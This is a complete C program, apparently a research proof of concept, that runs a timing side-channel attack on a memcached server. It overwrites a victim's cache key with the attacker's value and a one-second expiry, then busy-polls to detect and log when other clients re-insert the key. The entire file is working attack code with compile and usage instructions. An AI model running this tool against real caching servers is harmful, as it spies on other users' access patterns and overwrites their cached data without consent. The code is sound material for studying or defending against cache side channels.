/*
 * attacker.c
 * 
 * Flush+Reload side-channel attack on memcached.
 * Monitors client access patterns by manipulating TTL and busy checking.
 * 
 * USAGE:
 *   ./attacker <key> <value> [host] [port] [--quiet]
 * 
 * PARAMETERS:
 *   key     - The key to monitor
 *   value   - The value to set
 *   host    - Memcached server hostname (default: localhost)
 *   port    - Memcached server port (default: 11211)
 *   --quiet - Suppress console output (optional flag)
 * 
 * EXAMPLES:
 *   ./attacker mykey myvalue
 *   ./attacker test_key test_value localhost 11211
 *   ./attacker mykey myvalue localhost 11211 --quiet
 * 
 * OUTPUT:
 *   - Logs detected client access timestamps to ./attacker_guess.timestamp
 * 
 * ATTACK STRATEGY:
 *   1. GET the key - if HIT, replace with minimal TTL
 *   2. Wait for TTL to expire
 *   3. If still present after TTL, client re-inserted it
 *   4. If missing after TTL, busy check until reappears (client access detected)
 *   5. Log timestamp and repeat
 * 
 * COMPILATION:
 *   gcc -Wall -o attacker attacker.c -lmemcached -lrt
 */

#define _POSIX_C_SOURCE 199309L
#define _DEFAULT_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>
#include <signal.h>
#include <libmemcached/memcached.h>

#define MIN_TTL_SEC 1  // Minimal TTL to set (1 second)
#define BUSY_CHECK_INTERVAL_US 100  // Busy check every 100 microseconds
#define TIMESTAMP_FILE "attacker_guess.timestamp"

volatile sig_atomic_t keep_running = 1;
int quiet_mode = 0;  // Global flag for quiet mode

void signal_handler(int signum) {
    keep_running = 0;
}

// Get current timestamp in nanoseconds
long long get_timestamp_ns() {
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    return (long long)ts.tv_sec * 1000000000LL + ts.tv_nsec;
}

// Get current time in seconds (double precision)
double get_time_sec() {
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    return ts.tv_sec + ts.tv_nsec / 1e9;
}

int main(int argc, char *argv[]) {
    if (argc < 3) {
        fprintf(stderr, "Usage: %s <key> <value> [host] [port] [--quiet]\n", argv[0]);
        fprintf(stderr, "\nExample:\n");
        fprintf(stderr, "  %s mykey myvalue\n", argv[0]);
        return 1;
    }
    
    // Check for --quiet flag
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--quiet") == 0) {
            quiet_mode = 1;
            break;
        }
    }
    
    char *key = argv[1];
    char *value = argv[2];
    char *host = (argc >= 4 && strcmp(argv[3], "--quiet") != 0) ? argv[3] : "localhost";
    int port = (argc >= 5 && strcmp(argv[4], "--quiet") != 0) ? atoi(argv[4]) : 11211;
    
    size_t key_len = strlen(key);
    size_t value_len = strlen(value);
    
    // Setup signal handler
    signal(SIGINT, signal_handler);
    signal(SIGTERM, signal_handler);
    
    if (!quiet_mode) {
        printf("=== Memcached Flush+Reload Attack ===\n");
        printf("Server: %s:%d\n", host, port);
        printf("Target key: %s (length: %zu)\n", key, key_len);
        printf("Value: %s (length: %zu)\n", value, value_len);
        printf("Minimal TTL: %d seconds\n", MIN_TTL_SEC);
        printf("Timestamp file: %s\n\n", TIMESTAMP_FILE);
    }
    
    // Initialize memcached connection
    memcached_st *memc = memcached_create(NULL);
    if (!memc) {
        fprintf(stderr, "Failed to create memcached object\n");
        return 1;
    }
    
    memcached_return_t rc;
    memcached_server_st *servers = memcached_server_list_append(NULL, host, port, &rc);
    rc = memcached_server_push(memc, servers);
    memcached_server_list_free(servers);
    
    if (rc != MEMCACHED_SUCCESS) {
        fprintf(stderr, "Failed to connect: %s\n", memcached_strerror(memc, rc));
        memcached_free(memc);
        return 1;
    }
    
    if (!quiet_mode) {
        printf("Connected successfully!\n\n");
    }
    
    // Open timestamp log file
    FILE *timestamp_file = fopen(TIMESTAMP_FILE, "w");
    if (!timestamp_file) {
        fprintf(stderr, "Failed to open timestamp file: %s\n", TIMESTAMP_FILE);
        memcached_free(memc);
        return 1;
    }
    
    fprintf(timestamp_file, "# Timestamp(ns), Detection#, Event\n");
    fflush(timestamp_file);
    
    int detection_count = 0;
    double start_time = get_time_sec();
    
    if (!quiet_mode) {
        printf("Starting attack loop...\n\n");
    }
    
    while (keep_running) {
        // Step 1: Try to GET the key
        size_t retrieved_len;
        uint32_t flags;
        char *retrieved_value = memcached_get(memc, key, key_len, 
                                             &retrieved_len, &flags, &rc);
        
        if (rc == MEMCACHED_SUCCESS) {
            // Cache HIT - replace with minimal TTL
            free(retrieved_value);
            
            double current_time = get_time_sec();
            if (!quiet_mode) {
                printf("[%.2fs] GET HIT - Replacing with TTL=%d sec\n", 
                       current_time - start_time, MIN_TTL_SEC);
            }
            
            // Set the key with minimal TTL
            rc = memcached_set(memc, key, key_len, value, value_len, 
                             MIN_TTL_SEC, (uint32_t)0);
            
            if (rc != MEMCACHED_SUCCESS) {
                if (!quiet_mode) {
                    fprintf(stderr, "[%.2fs] Failed to set key with TTL: %s\n", 
                           current_time - start_time, memcached_strerror(memc, rc));
                }
                continue;
            }
            
            if (!quiet_mode) {
                printf("[%.2fs] Key set with TTL=%d sec, waiting for expiration...\n", 
                       current_time - start_time, MIN_TTL_SEC);
            }
            
            // Wait for TTL to expire (plus small margin)
            sleep(MIN_TTL_SEC);
            usleep(100000);  // Extra 100ms margin
            
            // Check if key still exists after TTL
            retrieved_value = memcached_get(memc, key, key_len, 
                                           &retrieved_len, &flags, &rc);
            
            if (rc == MEMCACHED_SUCCESS) {
                // Key still exists - client must have re-inserted it
                free(retrieved_value);
                current_time = get_time_sec();
                detection_count++;
                
                long long timestamp = get_timestamp_ns();
                
                if (!quiet_mode) {
                    printf("[%.2fs] *** CLIENT ACCESS DETECTED *** (key re-inserted during TTL)\n", 
                           current_time - start_time);
                    printf("         Detection #%d at timestamp: %lld ns\n\n", 
                           detection_count, timestamp);
                }
                
                fprintf(timestamp_file, "%lld, %d, CLIENT_REINSERT\n", 
                       timestamp, detection_count);
                fflush(timestamp_file);
                
                // Continue loop to set TTL again
                continue;
            } else if (rc == MEMCACHED_NOTFOUND) {
                // Key expired as expected - start busy checking
                current_time = get_time_sec();
                if (!quiet_mode) {
                    printf("[%.2fs] Key expired (MISS), starting busy check...\n", 
                           current_time - start_time);
                }
                
                int check_count = 0;
                
                while (keep_running) {
                    usleep(BUSY_CHECK_INTERVAL_US);
                    
                    retrieved_value = memcached_get(memc, key, key_len, 
                                                   &retrieved_len, &flags, &rc);
                    check_count++;
                    
                    if (rc == MEMCACHED_SUCCESS) {
                        // Key reappeared - client accessed it!
                        free(retrieved_value);
                        
                        detection_count++;
                        long long timestamp = get_timestamp_ns();
                        current_time = get_time_sec();
                        
                        if (!quiet_mode) {
                            printf("[%.2fs] *** CLIENT ACCESS DETECTED *** (key reappeared after %d checks)\n", 
                                   current_time - start_time, check_count);
                            printf("         Detection #%d at timestamp: %lld ns\n\n", 
                                   detection_count, timestamp);
                        }
                        
                        fprintf(timestamp_file, "%lld, %d, CLIENT_ACCESS\n", 
                               timestamp, detection_count);
                        fflush(timestamp_file);
                        
                        // Break out of busy check loop to restart attack cycle
                        break;
                    }
                    
                    // Print progress every 10000 checks
                    if (!quiet_mode && check_count % 10000 == 0) {
                        current_time = get_time_sec();
                        printf("[%.2fs] Still checking... (%d checks)\n", 
                               current_time - start_time, check_count);
                    }
                }
            } else {
                // Error during check
                if (!quiet_mode) {
                    fprintf(stderr, "[%.2fs] Error checking key after TTL: %s\n", 
                           get_time_sec() - start_time, memcached_strerror(memc, rc));
                }
                sleep(1);
            }
            
        } else if (rc == MEMCACHED_NOTFOUND) {
            // Cache MISS - key doesn't exist, wait for it to appear
            double current_time = get_time_sec();
            if (!quiet_mode) {
                printf("[%.2fs] Initial GET MISS - waiting for key to appear...\n", 
                       current_time - start_time);
            }
            
            int check_count = 0;
            
            while (keep_running) {
                usleep(BUSY_CHECK_INTERVAL_US * 10);  // Check less frequently initially
                
                retrieved_value = memcached_get(memc, key, key_len, 
                                               &retrieved_len, &flags, &rc);
                check_count++;
                
                if (rc == MEMCACHED_SUCCESS) {
                    free(retrieved_value);
                    current_time = get_time_sec();
                    if (!quiet_mode) {
                        printf("[%.2fs] Key appeared after %d checks\n", 
                               current_time - start_time, check_count);
                    }
                    break;
                }
                
                if (!quiet_mode && check_count % 1000 == 0) {
                    current_time = get_time_sec();
                    printf("[%.2fs] Waiting for key... (%d checks)\n", 
                           current_time - start_time, check_count);
                }
            }
            
        } else {
            // Error during GET
            if (!quiet_mode) {
                fprintf(stderr, "[%.2fs] Error during GET: %s\n", 
                       get_time_sec() - start_time, memcached_strerror(memc, rc));
            }
            sleep(1);
        }
    }
    
    // Final statistics
    if (!quiet_mode) {
        printf("\n=== Attack Summary ===\n");
        printf("Total detections: %d\n", detection_count);
        printf("Total runtime: %.2f seconds\n", get_time_sec() - start_time);
        printf("\nTimestamps logged to: %s\n", TIMESTAMP_FILE);
    }
    
    // Cleanup
    fclose(timestamp_file);
    memcached_free(memc);
    
    return 0;
}
